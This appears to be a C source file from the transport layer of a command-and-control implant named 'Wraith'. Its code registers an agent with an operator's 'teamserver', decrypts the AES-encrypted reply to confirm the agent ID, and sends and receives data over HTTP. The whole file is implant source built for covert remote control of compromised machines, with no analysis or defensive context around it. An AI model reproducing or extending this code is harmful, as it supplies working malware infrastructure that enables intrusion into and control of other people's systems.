#include <Wraith.h>

BOOL TransportInit( )
{
    PVOID  Data    = NULL;
    SIZE_T Size    = 0;
    BOOL   Success = FALSE;

    /* send the register package and see if the teamserver accepts us */
    if ( PackageTransmitNow( Instance->MetaData, &Data, &Size ) )
    {
        AESCTX AesCtx = { 0 };

        PRINTF( "register response: %p size: %d\n", Data, ( INT ) Size )

        /* decrypt what we got */
        AesInit( &AesCtx, Instance->Config.AES.Key, Instance->Config.AES.IV );
        AesXCryptBuffer( &AesCtx, Data, Size );

        if ( Data )
        {
            /* the teamserver answers with our agent id on success */
            PRINTF( "response id: %x ours: %x\n", ( UINT32 ) DREF_32( Data ), Instance->Session.AgentID )
            if ( Instance->Session.AgentID == ( DWORD ) DREF_32( Data ) )
            {
                Instance->Session.Connected = TRUE;
                Success = TRUE;
            }
        }
    } else {
        PRINTF( "register request failed\n" )
    }

    return Success;
}

BOOL TransportSend( PVOID Data, SIZE_T Size, PVOID* RecvData, PSIZE_T RecvSize )
{
    BUFFER Send = { 0 };
    BUFFER Resp = { 0 };

    Send.Buffer = Data;
    Send.Length = Size;

    if ( HttpSend( &Send, &Resp ) )
    {
        if ( RecvData ) {
            *RecvData = Resp.Buffer;
        }

        if ( RecvSize ) {
            *RecvSize = Resp.Length;
        }

        return TRUE;
    }

    return FALSE;
}
